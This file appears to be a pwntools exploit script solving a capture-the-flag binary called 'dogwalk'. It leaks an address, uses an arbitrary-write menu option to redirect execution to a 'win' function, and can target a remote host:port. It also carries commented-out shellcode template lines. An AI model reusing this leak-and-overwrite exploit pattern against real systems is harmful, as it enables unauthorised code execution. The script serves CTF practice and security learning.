#!/usr/bin/env nix-shell
#! nix-shell --pure -I nixpkgs=https://github.com/NixOS/nixpkgs/archive/c23193b943c6c689d70ee98ce3128239ed9e32d1.tar.gz -i python3 -p python3 -p python3Packages.pwntools
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template
from pwn import *
import sys

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'solve/dogwalk')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR


def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        PIE enabled
# FORTIFY:    Enabled
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No

def option(option: int):
    io.sendlineafter(b'[5] Give up :(\n', str(option).encode())

def leak_addr():
    option(4)
    io.recvuntil(b'You looked around, and found: ')
    leak = int(io.recvline()[:-1], 16)
    return leak

def write(addr: int, value: int):
    option(3)
    io.recvline()
    io.sendline(str(addr).encode())
    io.recvline()
    io.sendline(str(value).encode())

if len(sys.argv) == 2:
    host,port = sys.argv[1].split(":")
    port = int(port)
    io = remote(host, port)
else:
    io = start()

leak = leak_addr()
log.info('Leak @ ' + hex(leak))

offset = 0x3c

write_addr = leak + offset

write(write_addr, exe.sym['win'])
option(5)


# shellcode = asm(shellcraft.sh())
# payload = fit({
#     32: 0xdeadbeef,
#     'iaaa': [1, 2, 'Hello', 3]
# }, length=128)
# io.send(payload)
# flag = io.recv(...)
# log.success(flag)

io.stream()

